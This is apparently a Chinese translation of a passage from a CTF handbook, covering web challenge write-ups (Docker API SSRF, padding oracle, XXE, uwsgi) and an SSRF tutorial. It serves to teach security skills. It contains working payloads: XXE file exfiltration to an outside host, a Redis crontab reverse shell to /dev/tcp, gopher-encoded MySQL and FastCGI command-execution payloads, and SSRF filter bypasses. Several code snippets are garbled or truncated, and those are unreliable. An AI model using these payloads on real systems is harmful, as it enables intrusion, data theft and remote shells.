![](img/506531_1_En_1_Fig90_HTML.png)

图 1.90

结果

### 1.3.3.11 PrintMD (RealWorldCTF 2018 线上赛)

【简介】 本题提供的功能可以将在线编辑器 Markdown（`hackmd`）的内容渲染为可打印的形式。渲染方式分为客户端本地渲染和服务端远程渲染。

客户端可以进行本地调试，服务端远程渲染部分的代码如下：

```javascript
// render.js
const {Router} = require('address')
const {matchesUA} = require('browserslist-useragent')
const router = Router()
const axios = require('axios')
const md = require('../../plugins/md_srv')
router.post('/render', function (req, res, next) {
    let ret = {}
    ret.ssr = !matchesUA(req.body.ua, {
        browsers: ["last 1 version", "> 1%", "IE 10"],
        _allowHigherVersions: true
    });
    if (ret.ssr) {
        axios(req.body.url).then(r => {
            ret.mdbody = md.render(r.data)
            res.json(ret)
        })
    } else {
        ret.mdbody = md.render('# Please wait...')
        res.json(ret)
    }
});
module.exports = router
```

服务器上存在 Docker 环境，并且 Docker 服务已启动。

服务器上 flag 的路径是`/flag`。

【难度】 困难。

【知识点】 JavaScript 原型污染；`Axios` SSRF（UNIX Socket）攻击 Docker API 以读取本地文件。

【解题过程】 审计客户端经 Webpack 混淆的代码，找到应用中与服务端通信相关的逻辑，并对混淆后的代码进行反混淆。得到的源代码如下：

```javascript
validate: function(e) {
    return e.query.url && e.query.url.starsWith("https://hackmd.io/")
},
asyncData: function(ctx) {
    if(!ctx.query.url.endsWith("/download")){
        ctx.query.url += "/download";
    }
    ctx.query.ua = ctx.req.headers["user-agent"] || "";
    return axios.post("/api/render", qs.stringify({...ctx.query})).then(function(e) {
        return {...e.data, url: ctx.query.url}
    })
},
mounted: function() {
    if (!this.ssr){
        axios(this.url).then(function(t) {
            this.mdbody = md.render(t.data)
        })
    }
}
```

然后使用 HTTP 参数污染绕过`startsWith`的限制，同时对`req.body.url`（服务端）进行原型污染，使得服务端`Axios`在请求时会传入`socketPath`和`url`参数。接着利用 SSRF 漏洞攻击 Docker API，将`/flag`拉入 Docker 容器，并调用 Docker API 读取 Docker 中的文件。

具体攻击过程如下。




### 1.3.3.11 Docker API SSRF 挑战

*   ① 拉取轻量级镜像 `docker pull alpine:latest`。

    `url[method]=post&url[url]=http://127.0.0.1/images/create?fromImage=alpine:latest&url[socketPath]=/var/run/docker.sock&url=https://hackmd.io/aaa`

*   ② 创建容器 `docker create -v /flag:/flagindocker alpine --entrypoint "/bin/sh" --name ctf alpine:latest`。

    `url[method]=post&url[url]=http://127.0.0.1/containers/create?name=ctf&url[data][Image]=alpine:latest&url[data][Volumes][flag][path]=/flagindocker&url[data][Binds][]=/flag:/flagindocker:ro&url[data][Entrypoint][]=/bin/sh&url[socketPath]=/var/run/docker.sock&url=https://hackmd.io/aaa`

*   启动容器 `docker start ctf`。

    `url[method]=post&url[url]=http://127.0.0.1/containers/ctf/start&url[socketPath]=/var/run/docker.sock&url=https://hackmd.io/aaa`

*   获取容器中的 flag 文件。

    `url[method]=get&url[url]=http://127.0.0.1/containers/ctf/archive?path=/flagindocker&url[socketPath]=/var/run/docker.sock&url=https://hackmd.io/aaa`

**【总结】** 该挑战非常精巧新颖。由于`Axios`不支持`File`协议，选手需要利用 SSRF 控制服务器上的其他应用程序来读取文件。

类似于`Axios`模块可以进行 UNIX Socket 通信，`curl`组件也具备此能力。

### 1.3.3.2 粗心的佳佳 (PWNHUB)

**【简介】** 入口是一个 Drupal 服务。通过信息收集发现服务器的 23 端口开放了 FTP 服务，且 FTP 服务存在弱口令。使用弱口令登录 FTP 后，发现 FTP 目录中存在 Drupal 插件源码，该 Drupal 插件存在 SQL 注入漏洞，同时内网中有一台 Windows 计算机，开放了 80 端口（Web 服务）。

**【难度】** 中等。

**【知识点】** Padding Oracle Attack；Drupal 8.x 反序列化漏洞；Windows PHP 本地文件包含/读取的特殊利用技巧。

**【解题思路】** 根据题目提示，暴力破解出 FTP 登录密码，发现 FTP 存在弱登录密码。

审计下载的插件源码发现存在 SQL 注入漏洞，但用户输入需要先经过 AES-CBC 模式解密才能带入 SQL 语句。

```php
private function set_decrypt($id){
    if($c = Base64decode(Base64decode($id))){
        if($iv = substr($c, 0, 16)){
            if($pass = substr($c,17)){
                If($u = openssl_decrypt($pass, METHOD, SECRET_KEY, OPENSSL_RAW_DATA,$iv)){
                    return $u;
                }else{
                    die("hacker?");
                }
            }else{
                return 1;
            }
        }else{
            return 1;
        }
    }else{
        return 1;
    }
}

public function get_by_id(Request $request){
    $nid = $request->get('id');
    $nid = $this->set_decrypt($nid);
    //echo $nid;
    $this->waf($nid);
    $query = db_query("SELECT nid, title, body_value FROM node_field_data left JOIN node__body ON node_field_data.nid=node__body.entity_id WHERE nid = {$nid}")->fetchAssoc();
    return array(
        '#title' => $this->t($query['title']),
        '#markup' => '<p>' . $this->t($query['body_value']).' </p>',
    );
}
```

通过审计加密过程，发现可以利用 Padding Oracle Attack 伪造 SQL 注入语句的密文（见图 1.91），并继续利用 SQL 注入漏洞获取用户的邮箱和邮箱密码（见图 1.92）。

![图 1.91 Padding oracle attack](img/506531_1_En_1_Fig91_HTML.png)

![图 1.92 获取邮箱和密码](img/506531_1_En_1_Fig92_HTML.png)

使用邮箱信息登录，在邮箱中获取到泄露的在线文档地址，打开后恢复历史版本，找到管理员密码。使用恢复的管理员密码登录 Drupal 的管理员系统，在管理员系统中确定对应的 Drupal 版本，并发现反序列化漏洞。构造用于执行`phpinfo`函数的反序列化载荷结果如图 1.93 所示。

![图 1.93 phpinfo](img/506531_1_En_1_Fig93_HTML.png)

获得执行任意代码的权限后，可以扫描内网，发现存在一个提供 Web 服务的 Windows 主机，且该 Web 服务存在文件读取漏洞。

继续测试发现存在一定的 WAF，即危险文件名的文件无法上传。使用“<”作为文件名通配符可以绕过 WAF，例如“123333<.txt”。

**【总结】** Padding Oracle Attack 是一种结合密码学的常见 Web 安全攻击，需要学习掌握。

Windows PHP 可以使用通配符包含/读取文件，这是一种在不知道目录中文件名或 WAF 设置了特定拦截规则时读取文件的技巧。对应的通配符规则如下：在 Windows 上，“>”等价于正则通配符“?”，“<”等价于“*”，“"”等价于“.”。

### 1.3.3.13 教育机构

**【简介】** 挑战的服务器有一个评论框。评论框支持 XML 语法，可能导致 XXE；一半的 flag 存储在配置文件中；内网中存在一个 Web 服务。

**【难度】** 中等。

**【知识点】** 利用 XXE 漏洞读取文件和执行 SSRF 攻击。

**【解题思路】** 通过扫描网站的应用目录，发现网站的`.idea/workspace.xml`可能泄露，且在`workspace.xml`中有一段被注释的 XML 实体变量。挑战只有一个输入点（评论），因此测试是否存在 XXE 漏洞（输入 XML 头`<?xml version="1.0" encoding="utf-8"?>`，可以观察到响应中有错误），见图 1.94。

![图 1.94 响应中的错误](img/506531_1_En_1_Fig94_HTML.png)

根据错误信息中显示的`simplexml_load_string`函数，基本确认了 XXE 漏洞的存在，然后尝试构造远程实体调用来实现 Blind XXE 利用。构造的利用数据如下：

```xml
<!ENTITY % payload SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
<!ENTITY % int "<!ENTITY &#37; trick SYSTEM 'http://ip/test/?xxe_local=%payload;'>">
%int;%trick;
```

根据测试 XXE 存在时的错误信息，可以找到 Web 目录位置，利用 XXE 漏洞读取 Web 应用程序的源代码，发现一半的 flag 内容存在于`config.php`文件中。

```php
#/var/www/52dandan.cc/public_html/config.php
<?php
...
define(SECRETFILE,'/var/www/52dandan.com/public_html/youwillneverknowthisfile_e2cd3614b63ccdcbfe7c8f07376fe431');
...
?>
```

```
#youwillneverknowthisfile_e2cd3614b63ccdcbfe7c8f07376fe431
Ok,you get the first part of flag : 5bdd3b0ba1fcb40
then you can do more to get more part of flag
```

然后尝试搜索另一半 flag 但失败了。接着猜测另一半 flag 在内网中，因此读取`/etc/host`和`/proc/net/arp`以获取内网 IP：`192.168.223.18`。

利用 XXE 漏洞访问`192.168.223.18`的 80 端口（也可以进行端口扫描，这里只是猜测常见端口），在`192.168.223.18`主机上发现了一个 Web 服务和 SQL 注入漏洞。使用盲注获取另一半 flag。

```xml
<!ENTITY % payload SYSTEM "http://192.168.223.18/test.php?shop=3'-(case%a0when((1)like(1))then(0)else(1)end)-'1">
<!ENTITY % int "<!ENTITY &#37; trick SYSTEM 'http://ip/test/?xxe_local=%payload;'>">
%int;%trick;
```




【摘要】本挑战考察 PHP XXE 漏洞的文件读取与利用方法。不同语言的 XML 扩展所支持的协议可能不同。PHP 非常独特地保留了 PHP 协议，因此你可以使用 Base64 过滤器对文件内容进行编码，以避免因"&"和"<"等特殊字符导致盲注 XXE 被截断，从而可能造成漏洞利用失败。

### 1.3.3.14 魔法隧道 (RealworldCTF 2018)

【介绍】使用 Django 框架构建一个 Web 服务，该服务使用`pycurl`来请求用户传入的链接。

请求链接部分的源代码如下....
```python
def download(self, url):
    try:
        c = pycurl.Curl()
        c.setopt(pycurl.URL, url)
        c.setopt(pycurl.TIMEOUT, 10)
        response = c.perform_rb()
        c.close()
    except pycurl.error:
        response = b''
    return response
```

【难度】困难。

【知识点】通过 SSRF 漏洞攻击 uwsgi。

【解题思路】通过文件读取漏洞读取`file:///proc/mounts`文件，可以看到 Docker 目录的挂载状态，如图 1.95 所示。
![Fig. 1.95](img/506531_1_En_1_Fig95_HTML.png)

Fig. 1.95

结果

成功找到目录后，可以通过文件读取漏洞读取整个应用程序的源代码。
```sh
#! /bin/sh
BASE_DIR=$(pwd)
. /manage.py collectstatic --no-input
. /manage.py migrate --no-input
exec uwsgi --socket 0.0.0.0:8000 --module rwctf.wsgi --chdir ${BASE_DIR} --uid nobody --gid nogroup --cheaper-algo spare --cheaper 2 --cheaper-initial 4 --workers 10 --cheaper-step 1
```

通过 SSRF 漏洞利用 Gopher 协议攻击 uwsgi（注入`SCRIPT_NAME`以运行恶意 Python 脚本，或直接使用`EXEC`执行系统命令）。

【总结】本挑战需要通过 File 协议读取任意文件，以完成对服务器的信息收集，即通过`/proc/mounts`泄露应用路径，从而知道下一步需要读取哪个文件。

### 1.3.3.15 你能找到我吗？ (WHUCTF 2019)

【介绍】挑战中存在一个明显的文件包含漏洞，但已知信息是 flag 的相对路径...`/../flag`，并且在利用文件包含漏洞时发现了一个 WAF，它禁止相对路径跳转。
```php
<?php
error_reporting(0);
$file_name = @$_GET['file'];
if (preg_match('/\. \cr. /', $file_name) ! == 0){
    die("<h1> File names cannot have '...' </h1>");
}
...
```

【难度】简单。

【知识点】文件读取漏洞。

【解题思路】通过读取 Apache 配置文件找到 Web 目录。参见图 1.96。
![Fig. 1.96](img/506531_1_En_1_Fig96_HTML.png)

Fig. 1.96

通过读取 Apache 配置文件找到 Web 目录

一旦知道 Web 目录，就可以直接从 Web 目录构造 flag 文件的绝对路径，以绕过相对路径限制并读取 flag，参见图 1.97。
![Fig. 1.97](img/506531_1_En_1_Fig97_HTML.png)

Fig. 1.97

获取 flag

【总结】这是一个经典的文件读取挑战。主要考察选手对 Web 配置文件的信息收集能力。你需要通过读取 Apache 配置文件找到 Web 目录。通过构造绝对路径，可以绕过相对路径的限制来获取 flag 文件。

## 1.4 总结

在 CTF 的 Web 挑战中，信息收集、SQL 注入和任意文件读取漏洞是最常见和基础的漏洞。在比赛中遇到 Web 类型的挑战时，我们可以首先判断挑战中是否包含上述 Web 漏洞，并完成挑战。

第 2 章和第 3 章将介绍 Web 挑战中涉及的“进阶”和“扩展”级别的其他常见漏洞。“进阶”级别涉及的 Web 漏洞要求读者具备一定的基础和经验。“进阶”级别涉及更复杂的漏洞和技术点；“扩展”级别涉及更多与 Web 挑战相关的特性，例如 Python 安全问题。

© The Author(s), under exclusive license to Springer Nature Singapore Pte Ltd. 2022Nu1L TeamHandbook for CTFers[`doi.org/10.1007/978-981-19-0336-6_2`](https://doi.org/10.1007/978-981-19-0336-6_2)

# 2. 进阶 Web

Nu1L Team^(1 )(1)Nu1L Team, 中国上海

通过学习第 1 章，你可能对 Web 挑战有了基本的了解。然而，在实际比赛中，挑战通常由多个漏洞组成，而第 1 章提到的 Web 漏洞往往是一些复杂挑战的入门部分。例如，通过 SQL 注入获取后端系统密码，而后端系统存在上传漏洞。如何绕过上传 Webshell 以获取 flag 就成了关键。

本章将向读者介绍四种在比赛中利用技术多样、出现频率高的 Web 漏洞：SSRF 漏洞、命令执行漏洞、XSS 漏洞和文件上传漏洞。希望读者在学习本章的过程中，能够思考在发现“入门级”漏洞后，如何找到“进阶”漏洞。理解此类漏洞的成因和后果，我们才能更好地理解这些“进阶”漏洞。这种联系和结合也有助于形成解决 Web 挑战的思路。

## 2.1 SSRF 漏洞

SSRF（服务器端请求伪造）是一种允许攻击者通过构造输入来伪造服务器端请求的漏洞。由于请求源自内部，SSRF 漏洞通常针对从外部网络无法访问的内部系统。

SSRF 漏洞通常是由于服务器端可以从外部服务检索数据，但没有对目标地址和协议等关键参数进行过滤和限制，这使得攻击者可以自由地构造参数并发起意料之外的请求。

### 2.1.1 SSRF 原理分析

URL 的结构如下。
```
URI = scheme:[//authority]path[?query][#fragment]
```
权限组件分为以下三个部分（见图 2.1）。
```
[userinfo@]host[:port]
```
![Fig. 2.1](img/506531_1_En_2_Fig1_HTML.png)

Fig. 2.1

权限组件。（图片来源：维基百科）

方案由一串不区分大小写的字符组成，表示获取资源所需的协议。

在权限中，`userinfo`较少遇到。它是一个可选项，但 HTTP 通常使用匿名形式检索数据，如果需要认证，格式为`username:password`，以`@`结尾。

`host`表示访问资源的服务器，通常以域名形式出现，例如[baidu.​com](http://baidu.com)，但也可能是 IPv4、IPv6 地址的形式。

`port`是服务器端口。每个协议都有一个默认端口，例如 HTTP 的 80 端口和 FTP 的 21 端口。

`path`是资源的路径，通常使用"/"表示层次结构。

`query`是用户作为输入数据传递给服务器的查询字符串，用"?"表示。例如，传递给服务器的用户名和密码是"?username=admin&password=admin123"。

`fragment`是片段 ID，与查询不同，它不会传递给服务器，通常用于表示页面上的锚点。




理解 URL 构造对于理解如何绕过和利用它们非常有帮助。

以 PHP 为例，假设有一个服务请求远程图像并如下输出。

```php
<?php
$url = $_GET['url'];
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_HEADER, false);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
$res = curl_exec($ch);
header('content-type: image/png');
curl_close($ch);
echo $res;
?>
```

如果 URL 参数是图像的地址，图像将被直接打印，参见图 2.2。

![](img/506531_1_En_2_Fig2_HTML.png)

图 2.2

结果

然而，由于获取图像地址的 URL 参数没有经过任何过滤，攻击者可以通过修改地址或协议发起 SSRF 攻击。例如，将请求的 URL 修改为`file:///etc/passwd`将使用 FILE 协议读取`/etc/passwd`文件的内容（最常见的攻击类型），参见图 2.3。

![](img/506531_1_En_2_Fig3_HTML.png)

图 2.3

`/etc/passwd`的内容

### 2.1.2 SSRF 漏洞发现与测试

SSRF 漏洞通常出现在存在外部资源调用的场景中，例如社交服务分享功能、图像识别服务、网站抓取服务、远程资源请求（例如 WordPress `xmlrpc.php`）、文件处理服务（例如 XML 解析）等。在测试存在 SSRF 漏洞的应用程序时，你可以尝试控制并支持标准协议，包括但不限于以下几种。

*   `file://`：从文件系统获取文件内容，例如`file:///etc/passwd`。

*   `dict://`：字典服务器协议允许客户端访问更多字典源。在 SSRF 中可以获取目标服务器上运行的服务版本，参见图 2.4。

![](img/506531_1_En_2_Fig4_HTML.png)

图 2.4

服务版本

*   `gopher://`：分布式文档传递服务在 SSRF 漏洞攻击中扮演着重要角色。使用 Gopher 协议时，可以通过控制访问 URL 向指定服务器发送任意内容，例如 HTTP 请求、MySQL 请求等。因此，其攻击面非常广阔。

### 2.1.3 SSRF 漏洞攻击模式

#### 2.1.3.1 内部服务资产探测

SSRF 漏洞可以直接探测服务器端口的开放性，甚至探测网站所在内网的资产。如果确定存在 SSRF 漏洞，可以通过判断返回请求的成功与否来确定服务的开放性。例如，可以编写一个简单的 Python 利用脚本。

```python
##### encoding: utf-8
import requests as req
import time

ports = ['80', '3306', '6379', '8080', '8000']
session = req.Session()

for i in xrange(255):
    ip = '192.168.80.%d' % i
    for ports in ports:
        url = 'http://example.com/?url=http://%s:%s' % (ip, port)
        try:
            res = session.get(url, timeout=3)
            if len(res.content) > 0:
                print ip, port, 'is open'
        except:
            continue

print 'DONE'
```

运行结果如图 2.5 所示。

![](img/506531_1_En_2_Fig5_HTML.png)

图 2.5

结果

#### 2.1.3.2 使用 Gopher 协议扩展攻击面

1.  1.

    攻击 Redis

Redis 通常运行在内网，大多数用户将其绑定到`127.0.0.1:6379`，这通常是空的。通过 SSRF 漏洞获得对 Redis 未授权访问的攻击者可能能够添加、检查、删除或更改 Redis 的内容，甚至可以使用导出功能写入 Crontab、Webshell 和 SSH 公钥（使用导出功能写入的文件所有者是 Redis 的启动用户，通常是 root，如果启动用户权限较低则无法执行）。（攻击）。

如果一条指令错误，它将读取下一条，因此如果你能控制发送消息中的一行，你可以将其修改为 Redis 指令并批量执行指令以完成攻击。如果你能控制多行消息，那么你可以在单次连接中完成攻击。

在对 Redis 的攻击中，通常是写入 Crontab 反弹 shell，通常的攻击流程如下。

```
redis-cli flushall
echo -e "\n\n\n*/1 * * * * bash -i /dev/tcp/172.28.0.3/1234 0>&1\n\n" | redis-cli -x set 1
redis-cli config set dir /var/spool/cron/
redis-cli config set dbfilename root
redis-cli save
```

此时，我们使用`socat`通过以下命令获取数据包。

```
scoat -v tcp-listen:1234,fork tcp-connect:localhost:6379
```

将本地端口`1234`转发到端口`6379`，然后依次执行攻击过程的指令，将得到攻击数据，参见图 2.6。

![](img/506531_1_En_2_Fig6_HTML.png)

图 2.6

执行过程

然后，通过丢弃以`>`和`<`开头的数据（表示请求和返回）以及丢弃表示返回消息的`+OK`数据，将数据转换为 Gopher 协议 URL。在剩余数据中，将`\r`替换为`%0d`，将`\n`（换行符）替换为`%0a`，其中`$`进行 URL 编码，得到以下字符串。

```
*1%0d%0a%248%0d%0aflushall%0d%0a*3%0d%0a%243%0d%0aset%0d%0a%241%0d%0a1%0d%0a%2456%0d%0a%0a%0a*/1%20*%20*%20*%20bash%20-i%20&gt &%20/dev/tcp/172.28.0.3/1234%200>&1%0a%0a%0d%0a%0a*4%0d%0a%246%0d%0aconfig%0d%0a%243%0d%0aset%0d%0a%243%0d%0adir%0d%0d%0a%2416%0d%0a/var/spool/cron/%0d%0a*4%0d%0a%246%0d%0aconfig%0d 0d%0a%243%0d%0aset%0d%0a%2410%0d%0adbfilename%0d%0a%244%0d%0aroot%0d%0a*1%0d%0a%244%0d%0asave%0d%0a
```

如果你想直接在此字符串中更改反弹 IP 和端口，你需要同时更改前面的`$56`，其中`56`是写入 Crontab 的命令长度。例如，字符串将是

```
d\n\n*/1 * * * * bash -i >& /dev/tcp/172.28.0.3/1234 0>&1 d\n\n
```

要将反弹 IP 更改为`172.28.0.33`，你需要将`56`更改为`57`（56+1）。构造的字符串填充用于攻击，参见图 2.7，返回五个 OK，对应五条命令，并且目标机器上已写入 Crontab，参见图 2.8。

![](img/506531_1_En_2_Fig7_HTML.png)

图 2.7

执行过程

![](img/506531_1_En_2_Fig8_HTML.png)

图 2.8

Crontab 的内容

写入 Webshell 等与写入文件相同，只需修改目录、文件名并写入内容。

1.  2.

    攻击 MySQL

要攻击内网的 MySQL，我们需要了解其通信协议：MySQL 分为客户端和服务器，客户端连接服务器有四种方式：UNIX 套接字、内存共享、命名管道和 TCP/IP 套接字。

我们依赖第四种方法进行攻击，这发生在 MySQL 客户端连接时以及是否需要密码认证。当需要密码认证时，服务器发送一个盐值，然后客户端使用盐值加密密码并进行认证。当不需要密码认证时，直接使用第四种方法发送数据包。因此，只有在未授权空密码的情况下，才能在非交互模式下登录和操作 MySQL 数据库。




假设我们想要查询目标服务器数据库中的用户表。我们首先在本地创建一个新的用户表，然后使用 `tcpdump` 捕获数据包，并将捕获的流量写入文件 `/pcap/mysql.pcap`。命令如下。

```
tcpdump -i lo port 3306 -w /pcap/mysql.pcap
```

启动数据包捕获后，登录到 MySQL 服务器并执行查询，如图 2.9 所示。

![图 2.9 登录 MySQL 服务器](img/506531_1_En_2_Fig9_HTML.png)

然后使用 Wireshark 打开 `/pcap/mysql.pcap` 数据包，过滤 MySQL 数据包，选择任意一个数据包并右键单击它，从弹出的快捷菜单中选择 "追踪流 → TCP 流"，过滤从客户端到服务器的数据包，最后将格式调整为以下 HEX 转储，参见图 2.10。

![图 2.10 MySQL 日志数据](img/506531_1_En_2_Fig10_HTML.png)

这些数据包是从客户端到服务器的，并且包含了执行的完整命令流，然后进行 URL 编码，得到以下数据。

```
%a0%00%00%01%85%a6%7f%00%00%00%01%08%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%77%65%62%00%00%6d%79%73%71%6c%5f%6e%61%74%69%76%65%5f%70%61%73%73%77%6f%72%64%00%64%03%5f%6f%73%05%4c%69%6e%75%78%0c%5f%63%6c%69%65%6e%74%5f%6e%61%6d%65%08%6c%69%62%6d%79%73%71%6c%04%5f%70%69%64%03%31%37%31%0f%5f%63%6c%69%65%6e%74%5f%76%65%72%73%69%6f%6e%06%35%2e%36%2e%34%34%09%5f%70%6c%61%74%66%6f%72%6d%06%78%38%36%5f%36%34%0c%70%72%6f%67%72%61%6d%5f%6e%61%6d%65%05%6d%79%73%71%6c%21%00%00%00%03%73%65%6c%65%63%74%20%40%40%40%76%65%72%73%69%6f%6e%5f%63%6f%6d%6d%65%6e%74%20%6c%69%6d%69%74%20%31%12%00%00%00%03%53%45%4c%45%43%54%20%44%41%54%41%42%41%53%45%28%29%05%00%00%00%02%73%73%72%66%0f%00%00%00%03%73%68%6f%77%20%64%61%74%61%62%61%73%65%73%0c%00%00%00%03%73%68%6f%77%20%74%61%62%6c%65%73%06%00%00%00%04%75%73%65%72%00%00%13%00%00%00%00%03%73%65%6c%65%63%74%20%2a%20%66%72%6f%6d%20%75%73%65%72%01%00%00%00%00%01
```

执行攻击以获取用户表中的数据，参见图 2.11。

![图 2.11 攻击结果](img/506531_1_En_2_Fig11_HTML.png)

### 3. PHP-FPM 攻击

利用以下条件：`Libcurl`，版本 7.45.0 或更高；`PHP-FPM`，监听端口，版本 5.3.3 或更高；并且知道服务器上任意 PHP 文件的绝对路径。

`PHP-FPM` 是实现和管理 `FastCGI` 的进程。如果在 `PHP-FPM` 中使用 `FastCGI` 模式，通信可以分为两种类型：`TCP` 和 `UNIX` 套接字。

在 `TCP` 模式下，`Nginx` 监听本地端口，默认端口号为 9000，`Nginx` 通过 `FastCGI` 协议将客户端数据传递到端口 9000。

`Nginx` 配置文件如下。

```
location ~ \cr.php$ {
    index index.php index.html index.htm;
    include /etc/nginx/fastcgi_params;
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_index index.php;
    include fastcgi_params;
}
```

`PHP-FPM` 配置如下所示。

```
listen=127.0.0.1:9000
```

由于我们通过 `FastCGI` 与 `PHP-FPM` 通信，因此可以伪造 `FastCGI` 协议包来执行任意 PHP 代码，该协议只能传输配置信息、需要执行的文件名以及客户端数据（如 `GET`、`POST`、`cookies` 等），然后通过更改配置信息来执行任意代码。

`php.ini` 中有两个方便的配置项。

*   `auto_prepend_file`：在执行目标文件之前，包含 `auto_prepend_file` 中指定的文件，并且可以使用伪协议，如 `php://input`。

*   `auto_append_file`：在执行目标文件之后，包含 `auto_append_file` 指向的文件。

如果将 `auto_prepend_file` 设置为 `php://input`，则每个文件在执行前都会包含 `POST` 数据，但 `php://input` 需要启用 `allow_url_include`。此配置只能在 `php.ini` 中更改，但 `FastCGI` 协议中的 `PHP_ADMIN_VALUE` 选项可用于更改几乎任何配置（`disable_functions` 无法更改），并且可以通过设置 `PHP_ ADMIN_VALUE` 将 `allow_url_include` 更改为 `True`。这允许通过 `FastCGI` 协议执行任意代码。

使用 Exploit，该漏洞利用程序可在以下地址在线获取。

https://gist.github.com/phith0n/9615e2420f31048f7e30f3937356cf75

你需要知道服务器上一个 PHP 文件的绝对路径，因为它是确定包含文件是否存在所必需的，并且 `security.limit_extensions` 配置项必须以 `.php` 结尾。通常，你可以使用默认的 `/var/www/html/index.php`。如果无法知道 Web 目录，你可以查看默认 PHP 安装中的文件列表。参见图 2.12。

![图 2.12 默认 PHP 安装中的文件列表](img/506531_1_En_2_Fig12_HTML.png)

使用 Exploit 进行攻击的结果如图 2.13 所示。

![图 2.13 攻击结果](img/506531_1_En_2_Fig13_HTML.png)

使用 `nc` 监听一个端口并获取攻击流量。参见图 2.14。对其中的数据进行 URL 编码，得到。

![图 2.14 攻击流量](img/506531_1_En_2_Fig14_HTML.png)

```
%01%01%03%EF%00%08%00%00%00%00%01%00%00%00%00%00%00%00%00%01%04%03%EF%01%E7%00%00%0E%02CONTENT_LENGTH410C%10CONTENT_TYPEapplication/text%0B%04REMOTE_PORT9985%0B%09SERVER_NAMElocalhost%11%0BGATEWAY_interfacefastCGI/1.0%0F%0ESERVER_SOFTWAREphp/fcgiclient%0B%09REMOTE_ADDR127.0.0.1%0F%1BSCRIPT_FILENAME/usr/local/lib/php/PEAR.php%0B%1BSCRIPT_NAME/usr/local/lib/php/PEAR.php%09%1FPHP_VALUEauto_prepend_file%20%3D%20php%3A//input%0E%04REQUEST_METHODPOST%0B%02SERVER_PORT80%0F%08SERVER_PROTOCOLHTTP/1.1%0C%00QUERY_STRING%0F%16PHP_ADMIN_VALUEallow_url_include%20%3D%20On%0D%01DOCUMENT_ROOT/%0B%09SERVER_ADDR127.0.0.1%0B%1BREQUEST_URI/usr/local/lib/php/PEAR.php%01%04%03%EF%00%00%00%00%01%05%03%EF%00%29%00%00%3C%3Fphp%20var_dump%28shell_exec%28%27uname%20-a%27%29%29%3B%3F%3E%01%05%03%EF%00%00%00%00%00%00
```

攻击结果如图 2.15 所示。

![图 2.15 结果](img/506531_1_En_2_Fig15_HTML.png)

### 4. 攻击内网中的易受攻击的 Web 应用程序

内网上的 Web 应用程序往往忽视安全威胁，因为网络外部的攻击者无法访问它们。

假设内网中存在一个具有任意命令执行漏洞的 Web 应用程序，其代码如下。

```php
<?php var_dump(shell_exec($_POST['command'])); ?>
```

在本地监听任意端口，然后发送一个 `POST` 请求以捕获请求的数据包（参见图 2.16）。

![图 2.16 在本地监听任意端口](img/506531_1_En_2_Fig16_HTML.png)

移除监听器的端口号，得到以下数据包。

```
POST / HTTP/1.1
Host: 127.0.0.1
User-Agent: curl/7.52.1
Accept: */*
Content-Length: 16
Content-Type: application/x-www-form-urlencoded

command=ls -la /
```

将其更改为 `Gopher` 协议的 URL，并按照上述规则进行更改。执行 `uname -a` 命令。

```
POST%20/%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0aUser-Agent:%20curl/7.52.1%0d%0aAccept:%20*/*%0d%0aContent-Length:%2016%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0a%0d%0acommand=uname%20-a
```

攻击结果如图 2.17 所示。

![图 2.17 攻击结果](img/506531_1_En_2_Fig17_HTML.png)

#### 2.1.3.3 自动化 Gopher 组装



已经有人总结了各种协议并编写了自动转换的脚本，因此在大多数情况下无需手动抓包和转换。推荐的工具 [`github.com/tarunkant/Gopherus`](https://github.com/tarunkant/Gopherus) 如图 2.18 所示。

![](img/506531_1_En_2_Fig18_HTML.png)

图 2.18

SSRF 工具：Gopherus

### 2.1.4 SSRF 绕过

SSRF 也存在一些 WAF 绕过场景，本节将简要分析。

#### 2.1.4.1 IP 限制

在 URL 中使用封闭字母数字代替 IP 中的数字或字母（见图 2.19），或使用句点代替点（见图 2.20）。

![](img/506531_1_En_2_Fig19_HTML.png)

图 2.19

绕过结果

![](img/506531_1_En_2_Fig20_HTML.png)

图 2.20

绕过结果

如果服务器端过滤使用正则表达式过滤属于内网的 IP 地址，可以通过将 IP 地址转换为十六进制来绕过，例如将 `127.0.0.1` 转换为十六进制进行请求，见图 2.21。

![](img/506531_1_En_2_Fig21_HTML.png)

图 2.21

绕过结果

IP 地址可以分别转换为十进制、八进制和十六进制，分别为 `2130706433`、`17700000001` 和 `7F000001`。转换后进行请求时，十六进制前应加 `0x`，八进制前应加 `0`，见图 2.22。

![](img/506531_1_En_2_Fig22_HTML.png)

图 2.22

绕过结果

此外，IP 地址还有特殊的书写方式。例如，在 Windows 下，`0` 代表 `0.0.0.0`，而在 Linux 下，`0` 代表 `127.0.0.1`，见图 2.23。因此，在某些情况下可以使用 `http://0`。像 `127.0.0.1` 这样中间有 `0` 的地址，可以省略 `0`，见图 2.24。

![](img/506531_1_En_2_Fig23_HTML.png)

图 2.23

绕过结果

![](img/506531_1_En_2_Fig24_HTML.png)

图 2.24

绕过结果

#### 2.1.4.2 302 重定向

网络上存在一个名为 `xip.io` 的服务，访问时会重定向到任何服务子域名，例如 `127.0.0.1.xip.io`，见图 2.25。

![](img/506531_1_En_2_Fig25_HTML.png)

图 2.25

绕过结果

这种方法可能存在的一个问题是，传入的 URL 中包含关键字 `127.0.0.1`，这通常会被过滤，因此我们可以使用短网址将其重定向到特定的 IP 地址，例如短网址 [`dwz.cn/11SMa`](http://dwz.cn/11SMa)，见图 2.26。

![](img/506531_1_En_2_Fig26_HTML.png)

图 2.26

使用短网址绕过

有时服务器可能会过滤许多协议。例如，传入的 URL 中只允许 "http" 或 "https"，因此你可以在自己的服务器上编写一个 302 重定向，并使用 Gopher 协议攻击内网 Redis，见图 2.27。

![](img/506531_1_En_2_Fig27_HTML.png)

图 2.27

使用 302 绕过

#### 2.1.4.3 URL 解析问题

CTF 线上比赛中曾出现过多次利用组件解析规则差异导致绕过的挑战。

```php
<?php
highlight_file(__FILE__);
function check_inner_ip($url){
    $match_result = preg_match('/^(http|https)? :\/\/. *(\cr/)? *$/', $url);
    $match_result) $match_result){
